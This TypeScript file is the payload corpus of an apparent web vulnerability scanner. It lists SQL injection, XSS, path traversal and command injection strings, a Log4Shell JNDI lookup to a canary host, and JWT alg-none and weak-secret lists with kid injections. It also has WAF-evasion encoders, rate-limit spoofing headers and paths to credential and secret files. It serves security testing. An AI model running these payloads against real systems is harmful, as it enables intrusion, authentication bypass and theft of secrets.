// Curated payload corpus distilled from the PayloadsAllTheThings tree and
// cross-checked against SecLists, ProjectDiscovery nuclei-templates and
// HackTricks. This file is data only: nothing here performs network access.
//
// Source map (folder in `PayloadsAllTheThings-master/` → export):
//   Hidden Parameters                     → HIDDEN_PARAMETERS
//   HTTP Parameter Pollution              → HIDDEN_PARAMETERS, METHOD_OVERRIDE_*
//   Brute Force Rate Limit                → RATE_LIMIT_HEADERS
//   Reverse Proxy Misconfigurations       → RATE_LIMIT_HEADERS, CACHE_UNKEYED_HEADERS
//   Web Cache Deception                   → CACHE_UNKEYED_HEADERS, CACHE_DECEPTION_SUFFIXES
//   Cross-Site Request Forgery            → CSRF_*
//   JSON Web Token                        → JWT_*
//   Encoding Transformations              → WAF_ENCODERS
//   XSS Injection / SQL Injection         → WAF_PAYLOADS
//   Command Injection                     → WAF_PAYLOADS
//   Directory Traversal                   → WAF_PAYLOADS
//   Insecure Source Code Management       → SCM_PATHS
//   API Key Leaks                         → SECRET_PATHS
//   Insecure Management Interface         → MANAGEMENT_PATHS
//
// Every list is deliberately conservative: a payload only becomes a finding
// when the module can prove the behaviour with a paired control or a content
// signature. Payload-shaped strings are never reported as findings on their own.

export interface HeaderProbe {
  name: string;
  value: string;
}

export interface NamedPayload {
  name: string;
  value: string;
  kind?: 'sql' | 'xss' | 'traversal' | 'command' | 'jndi' | 'ssti';
}

// ────────────────────────────────────────────────────────────────────────────
// Hidden parameters (Hidden Parameters, Mass Assignment, HTTP Parameter Pollution)
// ────────────────────────────────────────────────────────────────────────────
// Common undocumented parameters that change behaviour when present. Keep the
// list short enough that a discovery phase stays inside a 60s function budget.
export const HIDDEN_PARAMETERS: string[] = [
  'debug', 'test', 'admin', 'internal', 'dev', 'development', 'staging',
  'preview', 'draft', 'sandbox', 'trace', 'verbose', 'log', 'logging',
  'config', 'settings', 'env', 'environment', 'version', 'format', 'output',
  'callback', 'jsonp', 'redirect', 'return', 'next', 'url', 'uri', 'target',
  'dest', 'destination', 'continue', 'file', 'filename', 'path', 'folder',
  'dir', 'document', 'template', 'theme', 'view', 'page', 'module', 'action',
  'method', 'command', 'cmd', 'exec', 'execute', 'shell', 'ping', 'host',
  'ip', 'port', 'domain', 'proxy', 'fetch', 'load', 'import', 'include',
  'user', 'username', 'uid', 'account', 'email', 'role', 'roles', 'admin_only',
  'is_admin', 'isAdmin', 'superuser', 'permission', 'permissions', 'scope',
  'token', 'auth', 'key', 'api_key', 'apikey', 'secret', 'password', 'passwd',
  'csrf', 'csrf_token', 'nonce', 'sig', 'signature', 'expires', 'exp',
  'limit', 'offset', 'page_size', 'per_page', 'sort', 'order', 'filter',
  'q', 'query', 'search', 'id', 'ids', 'ref', 'source', 'from', 'to',
  'type', 'kind', 'mode', 'state', 'status', 'active', 'enabled', 'disabled',
  '__proto__', 'constructor', 'prototype',
];

// ────────────────────────────────────────────────────────────────────────────
// Method override (HTTP Parameter Pollution, Reverse Proxy Misconfigurations)
// ────────────────────────────────────────────────────────────────────────────
export const METHOD_OVERRIDE_FIELDS: string[] = [
  '_method', '_Method', 'method', '_http_method', 'http_method',
  'X-HTTP-Method-Override', 'X-Method-Override', 'X-HTTP-Method',
];

export const METHOD_OVERRIDE_VALUES: string[] = [
  'GET', 'POST', 'PUT', 'PATCH', 'DELETE', 'HEAD', 'OPTIONS', 'TRACE',
];

export const METHOD_OVERRIDE_HEADERS: string[] = [
  'X-HTTP-Method-Override',
  'X-HTTP-Method',
  'X-Method-Override',
  'X-Original-Method',
  'X-Override-Method',
];

// ────────────────────────────────────────────────────────────────────────────
// Rate-limit evasion (Brute Force Rate Limit, Reverse Proxy Misconfigurations)
// ────────────────────────────────────────────────────────────────────────────
// Client-IP / forwarding headers that some stacks trust when keying the limit.
// Values are loopback or private addresses because those are the ones that
// commonly hit an "internal" bucket with a higher quota.
export const RATE_LIMIT_HEADERS: HeaderProbe[] = [
  { name: 'X-Forwarded-For', value: '127.0.0.1' },
  { name: 'X-Forwarded-For', value: '127.0.0.1, 10.0.0.1' },
  { name: 'X-Forwarded-For', value: '10.0.0.1, 127.0.0.1' },
  { name: 'X-Forwarded-For', value: '::1' },
  { name: 'X-Forwarded-For', value: 'localhost' },
  { name: 'X-Forwarded', value: 'for=127.0.0.1;proto=https' },
  { name: 'Forwarded', value: 'for=127.0.0.1;proto=https' },
  { name: 'X-Real-IP', value: '127.0.0.1' },
  { name: 'X-Client-IP', value: '127.0.0.1' },
  { name: 'X-Originating-IP', value: '127.0.0.1' },
  { name: 'X-Remote-IP', value: '127.0.0.1' },
  { name: 'X-Remote-Addr', value: '127.0.0.1' },
  { name: 'Client-IP', value: '127.0.0.1' },
  { name: 'True-Client-IP', value: '127.0.0.1' },
  { name: 'CF-Connecting-IP', value: '127.0.0.1' },
  { name: 'Fastly-Client-IP', value: '127.0.0.1' },
  { name: 'X-Azure-ClientIP', value: '127.0.0.1' },
  { name: 'X-Azure-SocketIP', value: '127.0.0.1' },
  { name: 'X-Cluster-Client-IP', value: '127.0.0.1' },
  { name: 'X-ProxyUser-Ip', value: '127.0.0.1' },
];

// ────────────────────────────────────────────────────────────────────────────
// Cache analysis (Web Cache Deception, Reverse Proxy Misconfigurations)
// ────────────────────────────────────────────────────────────────────────────
// Headers that are not part of a cache key on some CDNs but are reflected into
// the stored body or a redirect. `host`-kind values replace with a canary host;
// `url`-kind values are path-like and are used for override checks.
export const CACHE_UNKEYED_HEADERS: Array<HeaderProbe & { kind: 'host' | 'url' | 'scheme' }> = [
  { name: 'X-Forwarded-Host', value: '{host}', kind: 'host' },
  { name: 'X-Host', value: '{host}', kind: 'host' },
  { name: 'X-Forwarded-Server', value: '{host}', kind: 'host' },
  { name: 'X-Original-Host', value: '{host}', kind: 'host' },
  { name: 'X-Backend-Host', value: '{host}', kind: 'host' },
  { name: 'X-Forwarded-Prefix', value: '{url}', kind: 'url' },
  { name: 'X-Original-URL', value: '{url}', kind: 'url' },
  { name: 'X-Rewrite-URL', value: '{url}', kind: 'url' },
  { name: 'X-Forwarded-Scheme', value: 'http', kind: 'scheme' },
  { name: 'X-Forwarded-Proto', value: 'http', kind: 'scheme' },
  { name: 'X-Forwarded-Port', value: '80', kind: 'scheme' },
  { name: 'X-HTTP-Method-Override', value: 'GET', kind: 'scheme' },
];

// Static-looking suffixes that some origins ignore while a shared cache still
// stores the dynamic body under that key.
export const CACHE_DECEPTION_SUFFIXES: string[] = [
  '.css', '.js', '.ico', '.jpg', '.jpeg', '.png', '.gif', '.svg', '.webp',
  '.woff', '.woff2', '.ttf', '.json', '.txt', '.html', '.xml', '.pdf',
];

// Path delimiters and normalisation tricks used to split the cache key from
// the backend route. `{nonce}` and `{base}` are replaced by the module.
export const CACHE_PATH_VARIANTS: Array<{ name: string; path: string }> = [
  { name: 'semicolon suffix', path: '{base};authunt-{nonce}.css' },
  { name: 'semicolon delimiter', path: '{base};authunt-{nonce}' },
  { name: 'null byte', path: '{base}%00authunt-{nonce}.css' },
  { name: 'encoded null', path: '{base}%2500authunt-{nonce}.css' },
  { name: 'encoded slash', path: '{base}%2fauthunt-{nonce}.css' },
  { name: 'double slash', path: '{base}//authunt-{nonce}.css' },
  { name: 'dot segment', path: '{base}/./authunt-{nonce}.css' },
  { name: 'dot-dot segment', path: '{base}/../authunt-{nonce}.css' },
  { name: 'trailing dot', path: '{base}/authunt-{nonce}.' },
  // A literal `?` starts the query string, so it cannot test the path parser.
  // The encoded form survives URL construction and is decoded by front ends
  // that treat `%3f` as a path delimiter.
  { name: 'encoded question mark', path: '{base}%3fauthunt-{nonce}.css' },
];

// ────────────────────────────────────────────────────────────────────────────
// CSRF (Cross-Site Request Forgery)
// ────────────────────────────────────────────────────────────────────────────
// Token values that naive validators treat as "no token" or as a valid empty
// token. Compared against the real token response with a differential test.
export const CSRF_TOKEN_PLACEHOLDERS: string[] = [
  '', 'null', 'undefined', 'nil', 'none', 'false', '0', 'test', 'authunt-invalid-token',
];

// Origin/Referer values used to check whether the endpoint validates the
// request source at all. A same-response success is stronger evidence than a
// missing token alone.
export const CSRF_FOREIGN_ORIGINS: string[] = [
  'https://authunt-csrf.example',
  'null',
];

export const CSRF_METHOD_OVERRIDES: string[] = ['GET', 'POST', 'PUT', 'PATCH'];

// ────────────────────────────────────────────────────────────────────────────
// JWT (JSON Web Token)
// ────────────────────────────────────────────────────────────────────────────
export const JWT_ALG_NONE_VARIANTS: string[] = ['none', 'None', 'NONE', 'nOnE', 'noNe'];

// A small, high-signal subset of the public weak-secret corpus. The full
// wallarm/jwt-secrets list is thousands of entries; the engine also derives
// target-specific candidates (host, origin, label + suffix). HMAC matching is
// local and deterministic, so this is safe to run offline.
export const JWT_WEAK_SECRETS: string[] = [
  'secret', 'Secret', 'SECRET', 'secretkey', 'secret_key', 'secret-key',
  'jwt', 'jwtsecret', 'jwt_secret', 'jwt-secret', 'jsonwebtoken',
  'your_jwt_secret', 'your-256-bit-secret', 'change_this_super_secret_random_string',
  'changeme', 'change-me', 'changeit', 'default', 'defaultsecret',
  'password', 'Password', 'P@ssw0rd', 'passw0rd', 'admin', 'administrator',
  'test', 'testing', 'dev', 'development', 'development_secret', 'prod',
  'production', 'production_secret', 'staging', 'qa', 'demo',
  'key', 'keyboard', 'private', 'privatekey', 'private_key',
  's3cr3t', 's3cr3t!', 'supersecret', 'super_secret', 'super-secret',
  'mysecret', 'my_secret', 'my-secret', 'topsecret', 'top_secret',
  'authunt', 'authunt-secret', 'example', 'example-secret',
  '123456', '1234567890', '12345678', 'qwerty', 'letmein', 'welcome',
  '0', '1', 'null', 'undefined',
];

// `kid` values that turn key lookup into a file read, SQL probe or shell probe.
// For the path cases we sign with the known content of the target file, so an
// accepted token proves the server used that file as the HMAC key. The SQL and
// command probes are only reported when the response discloses an error/output.
export const JWT_KID_INJECTIONS: Array<{
  name: string;
  kid: string;
  secrets?: string[];
  evidence?: RegExp;
  severity: 'critical' | 'high';
}> = [
  { name: 'path traversal to /dev/null', kid: '../../../../../../dev/null', secrets: [''], severity: 'critical' },
  { name: 'absolute /dev/null', kid: '/dev/null', secrets: [''], severity: 'critical' },
  { name: 'path traversal to randomize_va_space', kid: '/proc/sys/kernel/randomize_va_space', secrets: ['2', '2\n', '0', '0\n'], severity: 'critical' },
  { name: 'relative randomize_va_space', kid: '../../../../proc/sys/kernel/randomize_va_space', secrets: ['2', '2\n', '0', '0\n'], severity: 'critical' },
  { name: 'SQL quote probe', kid: "'", severity: 'high', evidence: /SQL syntax|mysql_|mysqli|PostgreSQL.*ERROR|ORA-\d{4,5}|SQLite3?::|unclosed quotation mark|ODBC SQL Server/i },
  { name: 'SQL tautology probe', kid: "' OR '1'='1", severity: 'high', evidence: /SQL syntax|mysql_|mysqli|PostgreSQL.*ERROR|ORA-\d{4,5}|SQLite3?::|unclosed quotation mark|ODBC SQL Server/i },
  { name: 'command substitution probe', kid: '$(echo AUTHUNTKID)', severity: 'high', evidence: /AUTHUNTKID/ },
  { name: 'shell separator probe', kid: '; echo AUTHUNTKID', severity: 'high', evidence: /AUTHUNTKID/ },
];

// Claims that commonly drive authorization. When a weak secret is recovered we
// re-sign the token with these values and test whether the target accepts it.
export const JWT_PRIVILEGE_CLAIMS: string[] = [
  'admin', 'is_admin', 'isAdmin', 'is_superuser', 'superuser', 'role', 'roles',
  'scope', 'scopes', 'permissions', 'groups', 'user_type', 'type', 'level',
];

export const JWT_PRIVILEGE_VALUES: Array<string | number | boolean> = [
  'admin', 'administrator', 'superadmin', 'root', 'true', 1, true,
];

// ────────────────────────────────────────────────────────────────────────────
// WAF evasion (Encoding Transformations, XSS Injection, SQL Injection,
// Command Injection, Directory Traversal)
// ────────────────────────────────────────────────────────────────────────────
export const WAF_PAYLOADS: NamedPayload[] = [
  { name: 'SQL tautology', value: "' OR '1'='1", kind: 'sql' },
  { name: 'SQL union', value: "1' UNION SELECT NULL-- -", kind: 'sql' },
  { name: 'SQL comment', value: "admin'-- -", kind: 'sql' },
  { name: 'XSS svg', value: "<svg/onload=alert('AUTHUNTXSS')>", kind: 'xss' },
  { name: 'XSS script', value: "<script>alert('AUTHUNTXSS')</script>", kind: 'xss' },
  { name: 'XSS img', value: "\"><img src=x onerror=alert('AUTHUNTXSS')>", kind: 'xss' },
  { name: 'Path traversal unix', value: '../../../../../../etc/passwd', kind: 'traversal' },
  { name: 'Path traversal encoded', value: '..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd', kind: 'traversal' },
  { name: 'Command substitution', value: '; echo AUTHUNTCMD', kind: 'command' },
  { name: 'Command pipe', value: '| echo AUTHUNTCMD', kind: 'command' },
  { name: 'Log4Shell', value: '${jndi:ldap://authunt-canary.example/a}', kind: 'jndi' },
  { name: 'SSTI probe', value: '{{7*7}}', kind: 'ssti' },
];

// Encoders used to mutate a payload after it was blocked. Each returns a
// request-ready representation; the module decides whether the target reached
// the application instead of the block page.
export const WAF_ENCODERS: Array<{ name: string; encode: (value: string, kind?: string) => string }> = [
  { name: 'double URL encoding', encode: value => encodeURIComponent(encodeURIComponent(value)) },
  { name: 'single URL encoding', encode: value => encodeURIComponent(value) },
  { name: 'unicode %u encoding', encode: value => value.replace(/[<>'"(){};$|]/g, char => `%u${char.charCodeAt(0).toString(16).padStart(4, '0')}`) },
  { name: 'overlong UTF-8 dots', encode: value => value.replace(/\./g, '%c0%ae').replace(/\//g, '%c0%af') },
  { name: 'HTML entity encoding', encode: value => value.replace(/[<>'"&]/g, char => `&#${char.charCodeAt(0)};`) },
  { name: 'SQL comment spacing', encode: (value, kind) => kind === 'sql' ? value.replace(/\s+/g, '/**/') : value.replace(/\s+/g, '+') },
  { name: 'case mutation', encode: value => value.replace(/script/gi, match => match.split('').map((c, i) => i % 2 ? c.toUpperCase() : c.toLowerCase()).join('')) },
  { name: 'null-byte encapsulation', encode: value => `${encodeURIComponent(value)}%00` },
  { name: 'tab/newline spacing', encode: value => value.replace(/\s+/g, '%09') },
  { name: 'backslash escape', encode: value => value.replace(/'/g, "\\'") },
];

// ────────────────────────────────────────────────────────────────────────────
// Source-control, secret and management paths
// ────────────────────────────────────────────────────────────────────────────
// Only paths with a content signature the validator can prove are listed here
// as high severity. The scanner never reports a bare 200.
export const SCM_PATHS: Array<{ path: string; severity: 'critical' | 'high' | 'medium' }> = [
  { path: '/.git/HEAD', severity: 'critical' },
  { path: '/.git/config', severity: 'critical' },
  { path: '/.git/index', severity: 'critical' },
  { path: '/.git/logs/HEAD', severity: 'high' },
  { path: '/.git/logs/refs/heads/main', severity: 'high' },
  { path: '/.git/logs/refs/heads/master', severity: 'high' },
  { path: '/.git/packed-refs', severity: 'high' },
  { path: '/.git/refs/heads/main', severity: 'high' },
  { path: '/.git/refs/heads/master', severity: 'high' },
  { path: '/.svn/wc.db', severity: 'critical' },
  { path: '/.svn/entries', severity: 'critical' },
  { path: '/.hg/requires', severity: 'high' },
  { path: '/.hg/store/00manifest.i', severity: 'high' },
  { path: '/.bzr/README', severity: 'medium' },
  { path: '/CVS/Entries', severity: 'medium' },
  { path: '/CVS/Root', severity: 'medium' },
];

export const SECRET_PATHS: Array<{ path: string; severity: 'critical' | 'high' | 'medium' }> = [
  { path: '/.aws/config', severity: 'high' },
  { path: '/.azure/credentials', severity: 'critical' },
  { path: '/.docker/config.json', severity: 'critical' },
  { path: '/.pypirc', severity: 'critical' },
  { path: '/id_ed25519', severity: 'critical' },
  { path: '/.ssh/id_ed25519', severity: 'critical' },
  { path: '/.terraform/terraform.tfstate', severity: 'critical' },
  { path: '/terraform.tfstate.backup', severity: 'critical' },
  { path: '/serverless.yml', severity: 'medium' },
  { path: '/secrets.json', severity: 'critical' },
  { path: '/credentials.json', severity: 'critical' },
  { path: '/service-account.json', severity: 'critical' },
  { path: '/firebase-adminsdk.json', severity: 'critical' },
  { path: '/.envrc', severity: 'high' },
  { path: '/.flaskenv', severity: 'high' },
  { path: '/local.settings.json', severity: 'high' },
  { path: '/config.yaml', severity: 'medium' },
  { path: '/.vscode/settings.json', severity: 'medium' },
  { path: '/.idea/workspace.xml', severity: 'medium' },
  { path: '/auth.json', severity: 'high' },
  { path: '/.circleci/config.yml', severity: 'medium' },
  { path: '/bitbucket-pipelines.yml', severity: 'medium' },
];

export const MANAGEMENT_PATHS: Array<{ path: string; severity: 'critical' | 'high' | 'medium' | 'low' }> = [
  { path: '/actuator', severity: 'medium' },
  { path: '/actuator/env', severity: 'high' },
  { path: '/actuator/heapdump', severity: 'critical' },
  { path: '/actuator/threaddump', severity: 'high' },
  { path: '/actuator/mappings', severity: 'high' },
  { path: '/actuator/configprops', severity: 'high' },
  { path: '/actuator/beans', severity: 'medium' },
  { path: '/actuator/loggers', severity: 'medium' },
  { path: '/actuator/jolokia', severity: 'high' },
  { path: '/jolokia', severity: 'high' },
  { path: '/h2-console', severity: 'medium' },
  { path: '/manager/html', severity: 'high' },
  { path: '/host-manager/html', severity: 'high' },
  { path: '/manager/status', severity: 'medium' },
  { path: '/server-status', severity: 'medium' },
  { path: '/server-info', severity: 'medium' },
  { path: '/nginx_status', severity: 'low' },
  { path: '/phpinfo.php', severity: 'medium' },
  { path: '/swagger-ui.html', severity: 'low' },
  { path: '/v2/api-docs', severity: 'low' },
  { path: '/v3/api-docs', severity: 'low' },
  { path: '/openapi.json', severity: 'low' },
  { path: '/graphiql', severity: 'low' },
  { path: '/playground', severity: 'low' },
  { path: '/altair', severity: 'low' },
];

// CMS-specific high-value endpoints. These are probed by the CMS module and
// validated against the same content rules as the sensitive-file scanner.
export const CMS_PATHS: Record<string, Array<{ path: string; severity: 'critical' | 'high' | 'medium' | 'low' }>> = {
  wordpress: [
    { path: '/wp-json/wp/v2/users', severity: 'high' },
    { path: '/wp-json/', severity: 'low' },
    { path: '/wp-content/debug.log', severity: 'high' },
    { path: '/wp-content/backups/', severity: 'high' },
    { path: '/wp-config.php.bak', severity: 'critical' },
    { path: '/wp-config.php.old', severity: 'critical' },
    { path: '/wp-config.php~', severity: 'critical' },
    { path: '/wp-config.php.save', severity: 'critical' },
    { path: '/wp-config.php.swp', severity: 'critical' },
    { path: '/wp-config.php.txt', severity: 'critical' },
  ],
  drupal: [
    { path: '/CHANGELOG.txt', severity: 'medium' },
    { path: '/core/CHANGELOG.txt', severity: 'medium' },
    { path: '/sites/default/settings.php', severity: 'critical' },
    { path: '/sites/default/files/', severity: 'medium' },
    { path: '/update.php', severity: 'medium' },
    { path: '/install.php', severity: 'medium' },
    { path: '/core/install.php', severity: 'medium' },
  ],
  joomla: [
    { path: '/administrator/', severity: 'low' },
    { path: '/README.txt', severity: 'low' },
    { path: '/configuration.php', severity: 'critical' },
    { path: '/configuration.php.bak', severity: 'critical' },
    { path: '/htaccess.txt', severity: 'low' },
    { path: '/web.config.txt', severity: 'low' },
    { path: '/administrator/manifests/files/joomla.xml', severity: 'medium' },
  ],
};

// Flat discovery list for the wordlist generator. Entries are path-shaped and
// deduplicated by the generator; severity only orders the output.
export const CORPUS_DISCOVERY_PATHS: Array<{ path: string; severity: 'critical' | 'high' | 'medium' | 'low' }> = [
  ...SCM_PATHS,
  ...SECRET_PATHS,
  ...MANAGEMENT_PATHS,
  ...Object.values(CMS_PATHS).flat(),
];
